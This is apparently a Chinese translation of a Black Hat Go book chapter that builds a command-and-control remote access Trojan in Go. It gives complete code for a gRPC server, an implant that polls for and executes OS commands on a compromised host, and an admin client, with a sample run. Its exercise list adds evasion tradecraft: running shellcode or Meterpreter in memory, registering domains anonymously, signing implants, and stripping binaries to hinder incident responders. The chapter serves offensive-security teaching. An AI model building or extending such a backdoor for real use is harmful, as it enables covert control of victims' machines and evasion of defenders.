# 第14章：构建命令与控制 RAT

## 摘要

在本章中，我们将结合前面几章的内容，构建一个基本的命令与控制（C2）远程访问木马（remote access Trojan，RAT）。RAT 是攻击者用来在受害机器上远程执行操作的工具，例如访问文件系统、执行代码和嗅探网络流量。

构建这个 RAT 需要构建三个独立的工具：客户端植入程序（implant）、服务端和 admin 组件。植入程序是 RAT 在被攻陷的工作站上运行的部分。服务端负责与植入程序交互，很像 Cobalt Strike 的团队服务器（team server，这个广泛使用的 C2 工具的服务端组件）向被攻陷的系统发送命令。团队服务器用同一个服务同时承担服务端和管理功能，与之不同，我们会创建一个单独、独立的 admin 组件，专门用来下发命令。服务端则充当中间人，协调被攻陷的系统与通过 admin 组件操作的攻击者之间的通信。

设计 RAT 的方法有无数种。本章的重点是演示如何处理远程访问中客户端与服务端之间的通信。因此，我们先演示如何构建一个简单、粗糙的版本，再让你去做大幅改进，使你自己的版本更健壮。这些改进在很多情况下需要复用前面章节的内容和代码示例。你要运用自己的知识、创造力和解决问题的能力来完善这个实现。

## 开始

首先回顾一下要做的事：我们将创建一个服务端，它从 admin 组件（同样由我们创建）接收操作系统命令形式的工作；再创建一个植入程序，它定期轮询服务端以获取新命令，然后把命令输出发布回服务端；服务端再把结果交还给 admin 客户端，这样操作者（也就是你）就能看到输出。

我们先安装一个帮助处理这些网络交互的工具，并查看这个项目的目录结构。

### 安装 Protocol Buffers 以定义 gRPC API

我们将用 gRPC 构建所有网络交互。gRPC 是 Google 创建的高性能远程过程调用（RPC）框架。RPC 框架允许客户端通过标准的、已定义的协议与服务端通信，而无需了解任何底层细节。gRPC 框架运行在 HTTP/2 之上，以高效的二进制结构传输消息。

与 REST、SOAP 等其他 RPC 机制类似，我们的数据结构需要先定义好，才能方便地序列化和反序列化。幸运的是，有一种机制可以定义数据和 API 函数，让我们能把它们与 gRPC 一起使用。这种机制就是 Protocol Buffers（简称 Protobuf），它为 API 和复杂数据的定义提供了标准语法，定义写在 `.proto` 文件里。现有工具可以把这个定义文件编译成 Go 可用的接口存根和数据类型。实际上，这些工具可以生成多种语言的输出，也就是说，你可以用同一个 `.proto` 文件生成 C# 的存根和类型。

你要做的第一件事是在系统上安装 Protobuf 编译器。安装过程不在本书讨论范围内，不过你可以在官方 Go Protobuf 仓库 https://github.com/golang/protobuf/ 的“Installation”一节找到完整的安装说明。此外，顺便用下面的命令安装 gRPC 包：

```bash
> go get -u google.golang.org/grpc
```

### 创建项目工作区

接下来创建项目工作区。我们会创建四个子目录：三个分别存放三个组件（植入程序、服务端和 admin 组件），另一个存放 gRPC API 的定义文件。在每个组件目录中，创建一个与所在目录同名的 Go 文件，它属于自己的 `main` 包。这样每个组件都可以作为独立的程序单独编译和运行，并且在对组件运行 `go build` 时，会生成与目录同名、含义清晰的二进制文件。我们还会在 `grpcapi` 目录中创建名为 `implant.proto` 的文件，用来保存 Protobuf 模式（schema）和 gRPC API 定义。目录结构应如下所示：

```bash
$ tree
.
|-- client
|   |-- client.go
|-- grpcapi
|   |-- implant.proto
|-- implant
|   |-- implant.go
|-- server
    |-- server.go
```

创建好目录结构后，就可以开始构建实现了。在接下来的几节中，我们会逐个文件讲解其内容。

## 定义并构建 gRPC API

下一项工作是定义 gRPC API 将使用的功能和数据。构建和使用 REST 端点时，人们对它们有相当明确的预期（例如，使用 HTTP 动词和 URL 路径来定义对哪些数据执行什么操作），而 gRPC 则更随意。你实际上是定义一个 API 服务，并把该服务的函数原型和数据类型绑定到它上面。我们将使用 Protobuf 来定义 API。Protobuf 语法的完整说明用 Google 搜一下就能找到，这里只做简要介绍。

我们至少需要定义两个服务：一个是 admin 服务，供操作者向服务端发送操作系统命令（工作）；另一个是 implant 服务，供植入程序从服务端获取工作，并把命令输出发送回服务端。清单 14-1 展示了 `implant.proto` 文件的内容。（所有以 / 开头的代码清单路径，都位于配套的 GitHub 仓库 https://github.com/blackhat-go/bhg/ 下。）

```protobuf
//implant.proto
syntax = "proto3";
package grpcapi; ❶

// Implant defines our C2 API functions
service Implant { ❷
	rpc FetchCommand (Empty) returns (Command);
	rpc SendOutput (Command) returns (Empty);
}

// Admin defines our Admin API functions
service Admin { ❸
	rpc RunCommand (Command) returns (Command);
}

// Command defines a with both input and output fields
message Command { ❹
	string In = 1;
	string Out = 2;
}

// Empty defines an empty message used in place of null
message Empty { ❺
}
```

*清单 14-1：用 Protobuf 定义 gRPC API（[/ch-14/grpcapi/implant.proto](https://github.com/blackhat-go/bhg/blob/master/ch-14/grpcapi/implant.proto)）*

还记得我们打算把这个定义文件编译成 Go 专用的产物吗？为此，我们显式写上 `package grpcapi` ❶，告诉编译器把这些产物生成在 `grpcapi` 包下。包名是任意的，我们选这个名字是为了让 API 代码与其他组件保持分离。

接着，我们的模式定义了名为 `Implant` 的服务和名为 `Admin` 的服务。把它们分开，是因为我们预期 `Implant` 组件与 API 的交互方式不同于 `Admin` 客户端。例如，我们不希望 `Implant` 向服务端发送操作系统命令类的工作，就像我们不希望 `Admin` 组件向服务端发送命令输出一样。

我们在 `Implant` 服务上定义了两个方法：`FetchCommand` 和 `SendOutput` ❷。定义这些方法就像在 Go 中定义 `interface`：我们是在声明，`Implant` 服务的任何实现都必须实现这两个方法。`FetchCommand` 以一个 `Empty` 消息为参数，返回一个 `Command` 消息，用来从服务端取回所有尚未处理的操作系统命令。`SendOutput` 把一个 `Command` 消息（其中包含命令输出）发送回服务端。这些消息稍后会讲到，它们是任意的复杂数据结构，包含我们在端点之间来回传递数据所需的字段。

`Admin` 服务只定义了一个方法 `RunCommand`，它以一个 `Command` 消息为参数，并期望读回一个 `Command` 消息 ❸。它的用途是让你（RAT 的操作者）能够在运行着植入程序的远程系统上执行操作系统命令。

最后，我们定义要传递的两个消息：`Command` 和 `Empty`。`Command` 消息包含两个字段，一个用来保存操作系统命令本身（名为 `In` 的字符串），另一个用来保存命令输出（名为 `Out` 的字符串）❹。注意，消息名和字段名是任意的，但我们给每个字段都分配了一个数字。你可能会问，既然把 `In` 和 `Out` 定义成了字符串，为什么还要给它们分配数字？答案是，这里只是模式定义，而不是实现。这些数字表示字段在消息中出现的顺序位置：也就是说，`In` 先出现，`Out` 后出现。`Empty` 消息不包含任何字段 ❺。这是个变通的小技巧，因为 Protobuf 并不明确允许向 RPC 方法传入空值，或从 RPC 方法返回空值。

现在我们有了模式。要完成 gRPC 的定义，还需要编译这个模式。在 `grpcapi` 目录下运行下面的命令：

```bash
> protoc -I . implant.proto --go_out=plugins=grpc:./
```

这个命令在你完成前面提到的初始安装之后即可使用。它会在当前目录中查找名为 `implant.proto` 的 Protobuf 文件，并在当前目录生成 Go 专用的输出。成功执行后，`grpcapi` 目录中会出现一个名为 `implant.pb.go` 的新文件，其中包含 Protobuf 模式里所创建的服务和消息对应的 `interface` 与 `struct` 定义。我们将借助它来构建服务端、植入程序和 admin 组件。下面逐个来构建。

## 创建服务端

我们先从服务端开始，它接收来自 admin 客户端的命令，并接收来自植入程序的轮询。服务端是几个组件中最复杂的，因为它需要同时实现 `Implant` 和 `Admin` 两个服务。此外，由于它充当 admin 组件和植入程序之间的中间人，因此需要代理并管理双方来回传递的消息。

### 实现 Protocol 接口

先来看看 `server/server.go` 中服务端的内部实现（清单 14-2）。这里我们实现了服务端所需的接口方法，使其能够从共享通道读取命令，并向共享通道写入命令。

```go
type implantServer struct { ❶
	work, output chan *grpcapi.Command
}

type adminServer struct {
	work, output chan *grpcapi.Command
}

func NewImplantServer(work, output chan *grpcapi.Command) *implantServer { ❷
	s := new(implantServer)
	s.work = work
	s.output = output
	return s
}

func NewAdminServer(work, output chan *grpcapi.Command) *adminServer {
	s := new(adminServer)
	s.work = work
	s.output = output
	return s
}

func (s *implantServer) FetchCommand(ctx context.Context, empty *grpcapi.Empty) (*grpcapi.Command, error) { ❸
	var cmd = new(grpcapi.Command)
	select { ❹
	case cmd, ok := <-s.work:
		if ok {
			return cmd, nil
		}
		return cmd, errors.New("channel closed")
	default:
		// No work
		return cmd, nil
	}
}

func (s *implantServer) SendOutput(ctx context.Context, result *grpcapi.Command) (*grpcapi.Empty, error) { ❺
	s.output <- result
	return &grpcapi.Empty{}, nil
}

func (s *adminServer) RunCommand(ctx context.Context, cmd *grpcapi.Command) (*grpcapi.Command, error) { ❻
	var res *grpcapi.Command
	go func() {
		s.work <- cmd
	}()
	res = <-s.output
	return res, nil
}
```

*清单 14-2：定义服务端类型（[/ch-14/server/server.go](https://github.com/blackhat-go/bhg/blob/master/ch-14/server/server.go)）*

要提供 admin 和 implant 两套 API，我们需要定义服务端类型，并实现所有必需的接口方法。这是启动 `Implant` 或 `Admin` 服务的唯一方式。也就是说，我们必须正确定义 `FetchCommand(ctx context.Context, empty *grpcapi.Empty)`、`SendOutput(ctx context.Context, result *grpcapi.Command)` 和 `RunCommand(ctx context.Context, cmd *grpcapi.Command)` 这几个方法。为了让植入程序 API 和 admin API 互不干扰，我们把它们实现为各自独立的类型。

首先，我们创建名为 `implantServer` 和 `adminServer` 的结构体，由它们来实现所需的方法 ❶。两个类型包含相同的字段：两个通道，分别用于收发工作和命令输出。这是让服务端在 admin 组件和植入程序之间代理命令及其响应的一种相当简单的办法。

接下来，我们定义一对辅助函数 `NewImplantServer(work, output chan *grpcapi.Command)` 和 `NewAdminServer(work, output chan *grpcapi.Command)`，用来创建新的 `implantServer` 和 `adminServer` 实例 ❷。它们的存在只是为了确保通道被正确初始化。

接下来是有意思的部分：gRPC 方法的实现。你可能注意到，这些方法与 Protobuf 模式并不完全一致。例如，每个方法都接收一个 `context.Context` 参数，并返回一个 `error`。这是你之前运行的 `protoc` 命令在编译模式时，加到生成文件里每个接口方法定义上的。这让我们可以管理请求上下文并返回错误，这对大多数网络通信来说都是很标准的做法。编译器让我们不必在模式文件中显式地写出这些要求。

我们在 `implantServer` 上实现的第一个方法是 `FetchCommand(ctx context.Context, empty *grpcapi.Empty)`，它接收一个 `*grpcapi.Empty`，返回一个 `*grpcapi.Command` ❸。回想一下，我们之所以定义 `Empty` 类型，是因为 gRPC 不允许显式使用空值。我们不需要接收任何输入，因为客户端植入程序会把调用 `FetchCommand(ctx context.Context, empty *grpcapi.Empty)` 当作一种轮询机制，问的是：“嘿，你有工作给我吗？”这个方法的逻辑稍微复杂一点，因为只有真正有工作可发时，我们才能把工作发给植入程序。所以，我们对 `work` 通道使用 `select` 语句 ❹ 来判断是否有工作。以这种方式读取通道是非阻塞的，也就是说，如果通道里没有可读的内容，就会执行 `default` 分支。这正合我们的需要，因为植入程序会定期调用 `FetchCommand(ctx context.Context, empty *grpcapi.Empty)`，以近乎实时的节奏获取工作。如果通道中有工作，我们就返回该命令。在幕后，这个命令会被序列化，并通过网络发回植入程序。

`implantServer` 的第二个方法是 `SendOutput(ctx context.Context, result *grpcapi.Command)`，它把收到的 `*grpcapi.Command` 推入 `output` 通道 ❺。回想一下，我们定义的 `Command` 不仅有一个保存待执行命令的字符串字段，还有一个保存命令输出的字段。我们收到的 `Command` 的输出字段里已经填入了命令（由植入程序运行）的结果，因此 `SendOutput(ctx context.Context, result *grpcapi.Command)` 方法只需从植入程序取得这个结果，放入 admin 组件稍后会读取的通道即可。

`implantServer` 的最后一个方法是 `RunCommand(ctx context.Context, cmd *grpcapi.Command)`（译注：原文如此；按清单 14-2 的代码，它实际定义在 `adminServer` 类型上）。它接收一个尚未发送给植入程序的 `Command` ❻，这个 `Command` 代表 admin 组件希望植入程序执行的一个工作单元。我们用一个 goroutine 把这个工作放入 `work` 通道。由于使用的是无缓冲通道，这个操作会阻塞执行；而我们又需要能从 `output` 通道读取，所以用 goroutine 把工作放进通道，让执行继续往下走。随后执行会阻塞，等待 `output` 通道上的响应。我们实际上把这个流程变成了一组同步的步骤：向植入程序发送命令，然后等待响应；收到响应后，返回结果。同样，我们期望这个结果（一个 `Command`）的输出字段里，已经填入了植入程序执行操作系统命令的结果。

### 编写 `main()` 函数

清单 14-3 展示了 `server/server.go` 文件中的 `main()` 函数，它运行两个独立的服务：一个接收来自 admin 客户端的命令，另一个接收来自植入程序的轮询。使用两个监听器，是为了能限制对 admin API 的访问（我们不希望任何人都能与它交互），同时让植入程序监听一个可以从限制严格的网络中访问的端口。

```go
func main() {
	var ( ❶
		implantListener, adminListener net.Listener
		err                            error
		opts                           []grpc.ServerOption
		work, output                   chan *grpcapi.Command
	)
	work, output = make(chan *grpcapi.Command), make(chan *grpcapi.Command) ❷
	implant := NewImplantServer(work, output) ❸
	admin := NewAdminServer(work, output)
	if implantListener, err = net.Listen("tcp", fmt.Sprintf("localhost:%d", 4444)); err != nil { ❹
		log.Fatal(err)
	}
	if adminListener, err = net.Listen("tcp", fmt.Sprintf("localhost:%d", 9090)); err != nil {
		log.Fatal(err)
	}
	grpcAdminServer, grpcImplantServer := grpc.NewServer(opts...), grpc.NewServer(opts...) ❺
	grpcapi.RegisterImplantServer(grpcImplantServer, implant) ❻
	grpcapi.RegisterAdminServer(grpcAdminServer, admin)
	go func() { ❼
		grpcImplantServer.Serve(implantListener)
	}()
	grpcAdminServer.Serve(adminListener) ❽
}
```

*清单 14-3：运行 admin 和 implant 服务（[/ch-14/server/server.go](https://github.com/blackhat-go/bhg/blob/master/ch-14/server/server.go)）*

首先，我们声明变量 ❶。我们使用两个监听器：一个用于植入程序服务，一个用于 admin 服务。这样做是为了能在与植入程序 API 不同的端口上提供 admin API。

接着，我们创建用于在植入程序服务和 admin 服务之间传递消息的通道 ❷。注意，我们通过调用 `NewImplantServer(work, output)` 和 `NewAdminServer(work, output)` ❸，用同一组通道来初始化植入程序服务和 admin 服务。使用同一组通道实例，就能让 admin 服务和植入程序服务通过这些共享通道相互通信。

然后，我们为每个服务初始化网络监听器，把 `implantListener` 绑定到 4444 端口，把 `adminListener` 绑定到 9090 端口 ❹。通常我们会使用 80 或 443 端口，这两个 HTTP/HTTPS 端口一般都允许出站穿过网络，但在这个例子中，我们只是出于测试目的随便选了端口，同时也避免干扰开发机上运行的其他服务。

网络层的监听器定义好了，接下来设置 gRPC 服务和 API。我们调用 `grpc.NewServer()` 创建两个 gRPC 服务实例（一个用于 admin API，一个用于植入程序 API）❺。这会初始化核心的 gRPC 服务器，由它替我们处理所有网络通信等事务，我们只需要告诉它使用我们的 API。具体做法是调用 `grpcapi.RegisterImplantServer(grpcImplantServer, implant)` ❻ 和 `grpcapi.RegisterAdminServer(grpcAdminServer, admin)`，注册 API 实现的实例（在我们的例子中名为 `implant` 和 `admin`）。注意，虽然我们创建了名为 `grpcapi` 的包，但从未定义过这两个函数，它们是由 `protoc` 命令定义的。`protoc` 在 `implant.pb.go` 中创建了这些函数，用来创建植入程序和 admin 两个 gRPC API 服务的新实例。相当巧妙！

至此，我们已经定义了 API 的实现，并把它们注册成了 gRPC 服务。最后要做的是调用 `grpcImplantServer.Serve(implantListener)` 来启动植入程序服务 ❼。我们在 goroutine 中执行它，以避免代码被阻塞。毕竟，我们还要启动 admin 服务，也就是调用 `grpcAdminServer.Serve(adminListener)` ❽。

服务端到此就完成了，你可以通过 `go run server/server.go` 启动它。当然，现在没有任何东西与服务端交互，所以什么也不会发生。我们继续看下一个组件：植入程序。

## 创建客户端植入程序

客户端植入程序被设计为在被攻陷的系统上运行。它充当后门，让我们可以通过它运行操作系统命令。在这个例子中，植入程序会定期轮询服务端，请求工作。如果没有工作，什么也不会发生；否则，植入程序会执行操作系统命令，并把输出发送回服务端。

清单 14-4 展示了 `implant/implant.go` 的内容。

```go
func main() {
	var (
		opts   []grpc.DialOption
		conn   *grpc.ClientConn
		err    error
		client grpcapi.ImplantClient ❶
	)

	opts = append(opts, grpc.WithInsecure())
	if conn, err = grpc.Dial(fmt.Sprintf("localhost:%d", 4444), opts...); err != nil { ❷
		log.Fatal(err)
	}
	defer conn.Close()
	client = grpcapi.NewImplantClient(conn) ❸

	ctx := context.Background()
	for { ❹
		var req = new(grpcapi.Empty)
		cmd, err := client.FetchCommand(ctx, req) ❺
		if err != nil {
			log.Fatal(err)
		}
		if cmd.In == "" {
			// No work
			time.Sleep(3 * time.Second)
			continue
		}

		tokens := strings.Split(cmd.In, " ") ❻
		var c *exec.Cmd
		if len(tokens) == 1 {
			c = exec.Command(tokens[0])
		} else {
			c = exec.Command(tokens[0], tokens[1:]...)
		}
		buf, err := c.CombinedOutput() ❼
		if err != nil {
			cmd.Out = err.Error()
		}
		cmd.Out += string(buf)
		client.SendOutput(ctx, cmd) ❽
	}
}
```

*清单 14-4：创建植入程序（[/ch-14/implant/implant.go](https://github.com/blackhat-go/bhg/blob/master/ch-14/implant/implant.go)）*

植入程序的代码只有一个 `main()` 函数。我们从声明变量开始，其中包括一个 `grpcapi.ImplantClient` 类型的变量 ❶。这个类型是 `protoc` 命令自动为我们创建的，它包含了实现远程通信所需的全部 RPC 函数存根。

然后，我们通过 `grpc.Dial(target string, opts... DialOption)` 与运行在 4444 端口的植入程序服务建立连接 ❷。我们把这个连接用于调用 `grpcapi.NewImplantClient(conn)` ❸（这是 `protoc` 为我们创建的函数）。现在我们有了 gRPC 客户端，它应该已经与植入程序服务建立了连接。

代码接着用一个无限 `for` 循环 ❹ 轮询植入程序服务，反复检查是否有需要执行的工作。它通过调用 `client.FetchCommand(ctx, req)` 来实现，向其传入请求上下文和一个 `Empty` 结构体 ❺。在幕后，它会连接到我们的 API 服务。如果收到的响应的 `cmd.In` 字段里没有任何内容，就暂停 3 秒后重试。收到一个工作单元时，植入程序调用 `strings.Split(cmd.In, " ")` ❻，把命令拆分成单独的单词和参数。这是必要的，因为 Go 执行操作系统命令的语法是 `exec.Command(name, args...)`，其中 `name` 是要运行的命令，`args...` 是该操作系统命令用到的所有子命令、标志和参数的列表。Go 这样设计是为了防止操作系统命令注入，但它让执行变得复杂，因为必须先把命令拆分成相应的部分才能运行。我们通过运行 `c.CombinedOutput()` ❼ 来执行命令并收集输出。最后，我们取出该输出，发起 gRPC 调用 `client.SendOutput(ctx, cmd)`，把命令及其输出发送回服务端 ❽。

植入程序到此就完成了，你可以通过 `go run implant/implant.go` 运行它，它应该会连接到你的服务端。同样，这会让人觉得虎头蛇尾，因为现在还没有工作要做：只有几个正在运行的进程，建立了连接，却没有做任何有意义的事。我们来解决这个问题。

## 构建 admin 组件

admin 组件是 RAT 的最后一部分，我们将在这里真正产生工作。工作会通过 admin gRPC API 发送给服务端，服务端再把它转发给植入程序；服务端拿到植入程序的输出后，再把它发回 admin 客户端。清单 14-5 展示了 `client/client.go` 中的代码。

```go
func main() {
	var (
		opts   []grpc.DialOption
		conn   *grpc.ClientConn
		err    error
		client grpcapi.AdminClient ❶
	)

	opts = append(opts, grpc.WithInsecure())
	if conn, err = grpc.Dial(fmt.Sprintf("localhost:%d", 9090), opts...); err != nil { ❷
		log.Fatal(err)
	}
	defer conn.Close()
	client = grpcapi.NewAdminClient(conn) ❸

	var cmd = new(grpcapi.Command)
	cmd.In = os.Args[1] ❹
	ctx := context.Background()
	cmd, err = client.RunCommand(ctx, cmd) ❺
	if err != nil {
		log.Fatal(err)
	}
	fmt.Println(cmd.Out) ❻
}
```

*清单 14-5：创建 admin 客户端（[/ch-14/client/client.go](https://github.com/blackhat-go/bhg/blob/master/ch-14/client/client.go)）*

我们先定义 `grpcapi.AdminClient` 变量 ❶，与运行在 9090 端口的 admin 服务建立连接 ❷，再在调用 `grpcapi.NewAdminClient(conn)` 时使用这个连接 ❸，创建 admin gRPC 客户端的实例。（记住，`grpcapi.AdminClient` 类型和 `grpcapi.NewAdminClient()` 函数都是 `protoc` 为我们创建的。）继续之前，不妨把这个客户端的创建过程与植入程序的代码比较一下，留意它们的相似之处，也留意类型、函数调用和端口上的细微差别。

假设存在命令行参数，我们就从中读取操作系统命令 ❹。当然，如果检查一下是否传入了参数，代码会更健壮，但这个例子里我们不必操心。我们把这个命令字符串赋给 `cmd.In`，再把 `cmd`（一个 `*grpcapi.Command` 实例）传给 gRPC 客户端的 `RunCommand(ctx context.Context, cmd *grpcapi.Command)` 方法 ❺。在幕后，这个命令会被序列化，并发送到我们之前创建的 admin 服务。收到响应后，我们期望输出里已经填入了操作系统命令的结果，然后把该输出写到控制台 ❻。

## 运行 RAT

现在，假设服务端和植入程序都在运行，你就可以通过 `go run client/client.go command` 来执行 admin 客户端。你应该会在 admin 客户端的终端收到输出，并显示在屏幕上，如下所示：

```bash
$ go run client/client.go 'cat /etc/resolv.conf'
domain Home
nameserver 192.168.0.1
nameserver 205.171.3.25
```

这样就行了：一个可以工作的 RAT。输出展示的是远程文件的内容。再运行一些其他命令，看看你的植入程序如何工作。

## 改进 RAT

正如本章开头所说，我们有意让这个 RAT 保持小巧，功能很少。它的扩展性不好，处理错误和连接中断的方式也不优雅，还缺少许多基本功能，比如躲避检测、在网络中横向移动、提升权限等。

我们没有在示例中做这些改进，而是列出一系列你可以自己动手完成的增强项。我们会讨论其中的一些注意事项，但把每一项都留作练习。要完成这些练习，你可能需要参考本书的其他章节，深入阅读 Go 包文档，并尝试使用通道和并发。这是一个检验你的知识和技能的实战机会。去吧，年轻的学徒（Padawan），为我们争光。

### 加密你的通信

所有 C2 工具都应该加密其网络流量！这对植入程序与服务端之间的通信尤其重要，因为在任何现代企业环境中，你都应该预期会遇到出站网络监控。

修改你的植入程序，让这些通信使用 TLS。这需要你在客户端和服务端为 `[]grpc.DialOption` 切片设置额外的值。顺便说一句，你最好修改代码，让服务绑定到指定的网络接口，并默认监听和连接 localhost，这样可以防止未经授权的访问。

你必须考虑的一个问题是，如何管理植入程序中的证书和密钥，尤其是在执行基于证书的双向认证时。应该把它们硬编码吗？存放在远程？还是在运行时用某种神秘手段推导出来，以判断植入程序是否有权连接你的服务端？

### 处理连接中断

既然谈到通信，那么如果植入程序连不上服务端，或者服务端在植入程序运行时挂了，会发生什么？你可能已经注意到，这会让一切中断：植入程序会退出。植入程序一旦退出，你就失去了对该系统的访问。这可是个不小的问题，尤其是当初始入侵的方式很难复现时。

请解决这个问题。给你的植入程序增加一些韧性，让它在连接丢失时不会立刻退出。这很可能需要把 `implant.go` 文件中对 `log.Fatal(err)` 的调用，替换为再次调用 `grpc.Dial(target string, opts ...DialOption)` 的逻辑。

### 注册植入程序

你会希望能够跟踪你的植入程序。目前，我们的 admin 客户端发送命令时，预期只存在一个植入程序。我们没有任何办法跟踪或注册植入程序，更不用说向某个特定的植入程序发送命令了。

请添加相应功能，让植入程序在首次连接时向服务端注册自己，并让 admin 客户端能够获取已注册植入程序的列表。你可以为每个植入程序分配一个唯一的整数，也可以使用 UUID（参见 [https://github.com/google/uuid/](https://github.com/google/uuid/)）。这需要同时修改 admin API 和植入程序 API，从 `implant.proto` 文件开始：在 `Implant` 服务中添加 `RegisterNewImplant` RPC 方法，在 `Admin` 服务中添加 `ListRegisteredImplants` 方法。然后用 `protoc` 重新编译模式，在 `server/server.go` 中实现相应的接口方法，并在 `client/client.go`（admin 一侧）和 `implant/implant.go`（植入程序一侧）的逻辑中加入新功能。

### 添加数据库持久化

如果你完成了本节前面的练习，就已经让植入程序具备了抵御连接中断的韧性，并设置好了注册功能。此时，你很可能是在 `server/server.go` 的内存中维护已注册植入程序的列表。如果需要重启服务端，或者服务端挂了怎么办？你的植入程序会不断重连，但重连时，服务端并不知道哪些植入程序已经注册，因为植入程序与其 UUID 的映射已经丢失了。

请更新服务端代码，把这些数据存入你选择的数据库。如果想要一个相当快速、简单且依赖最少的方案，可以考虑 SQLite 数据库。有几个 Go 驱动可用，我们个人用的是 go-sqlite3（[https://github.com/mattn/go-sqlite3/](https://github.com/mattn/go-sqlite3/)）。

### 支持多个植入程序

实际使用中，你会希望支持多个植入程序同时轮询服务端以获取工作。这会让你的 RAT 更有用，因为它可以管理不止一个植入程序，但这同样需要相当大的改动。

这是因为，当你想在某个植入程序上执行命令时，通常希望只在某个特定的植入程序上执行，而不是由第一个来轮询服务端的植入程序去执行。你可以依靠注册时创建的植入程序 ID，让各个植入程序互不干扰，并把命令和输出正确地分发出去。请实现这个功能，使你能够明确选择由哪个植入程序来运行命令。

让这套逻辑更复杂的是，你还要考虑到可能有多个 admin 操作者同时发送命令，这在团队协作时很常见。这意味着你很可能需要把 `work` 和 `output` 通道从无缓冲改成有缓冲的，以便在有多条消息在途时避免执行被阻塞。不过，要支持这种多路复用，你还需要实现一种机制，把请求者与其对应的响应匹配起来。例如，如果两个 admin 操作者同时向植入程序发送工作，植入程序会产生两个单独的响应。如果操作者 1 发送 `ls` 命令，操作者 2 发送 `ifconfig` 命令，那么操作者 1 收到 `ifconfig` 的命令输出就不合适了，反之亦然。

### 为植入程序添加功能

我们的实现只期望植入程序接收并运行操作系统命令。然而，其他 C2 软件还包含许多其他便利的功能，我们也会希望拥有。例如，如果能向植入程序上传文件或从中下载文件，那就太好了。能运行原始 shellcode 也可能很不错，比如我们想在不接触磁盘的情况下派生一个 Meterpreter shell。请扩展现有功能，以支持这些附加特性。

### 串联操作系统命令

由于 Go 的 `os/exec` 包创建和运行命令的方式，目前你无法把一个命令的输出通过管道作为输入传给第二个命令。例如，`ls -la | wc -l` 在我们当前的实现中就行不通。要解决这个问题，你需要摆弄一下命令变量，它是在调用 `exec.Command()` 创建命令实例时创建的。你可以修改其标准输入和标准输出属性，对它们进行适当的重定向。与 `io.Pipe` 结合使用时，就能让一个命令（例如 `ls -la`）的输出充当后一个命令（`wc -l`）的输入。

### 增强植入程序的伪装性并践行良好的 OPSEC

在本节第一个练习中给植入程序添加加密通信时，你用的是自签名证书吗？如果是，传输层和后端服务器可能会引起设备和检查代理（inspecting proxy）的怀疑。你可以改为使用私密或匿名的联系信息注册一个域名，再配合证书颁发机构的服务来创建合法证书。此外，如果有条件，可以考虑获取一个代码签名证书，用来为植入程序的二进制文件签名。

另外，考虑修改源代码所在路径的命名方案。构建二进制文件时，文件中会包含包路径，具有描述性的路径名可能会让事件响应人员追查到你。此外，构建二进制文件时，可以考虑去掉调试信息，这样还有个额外的好处：二进制文件会更小，也更难反汇编。可以用下面的命令实现：

```bash
$ go build -ldflags="-s -w" implant/implant.go
```

这些标志会传给链接器，用来去除调试信息并精简（strip）二进制文件。

### 添加 ASCII 艺术

你的实现可能一团糟，但只要有 ASCII 艺术，它就是正牌货。好吧，我们不是认真的。不过不知为什么，每个安全工具似乎都有 ASCII 艺术，所以也许你也该给你的工具加上。问候语（greetz）可选。

## 总结

Go 是编写跨平台植入程序的绝佳语言，比如你在本章构建的 RAT。创建植入程序可能是这个项目中最困难的部分，因为与 C# 加 Windows API 这类专为操作系统 API 设计的语言相比，用 Go 与底层操作系统交互颇具挑战。此外，由于 Go 构建的是静态编译的二进制文件，植入程序的体积可能较大，这可能会给投递带来一些限制。

但对于后端服务，没有比 Go 更好的了。本书的一位作者（Tom）与另一位作者（Dan）有个一直在进行的赌约：如果他不再用 Go 写后端服务和通用工具，就要付 1 万美元。目前看不出他有近期转换的迹象（尽管 Elixir 看起来很酷）。运用本书介绍的所有技术，你应该已经有了扎实的基础，可以开始构建一些健壮的框架和工具了。

我们希望你喜欢阅读本书，并像我们写作时一样乐在练习之中。我们鼓励你继续编写 Go 代码，用从本书学到的技能构建小工具，来增强或取代你当前的工作任务。随着经验的积累，再着手更大的代码库，构建一些出色的项目。想继续提升技能，可以看看一些流行的大型 Go 项目，尤其是大型组织的项目。观看 GopherCon 等会议的演讲，它们能带你了解更高级的主题，并讨论编程中的陷阱和改进方法。最重要的是，玩得开心。如果你做出了什么巧妙的东西，告诉我们吧！回头见。
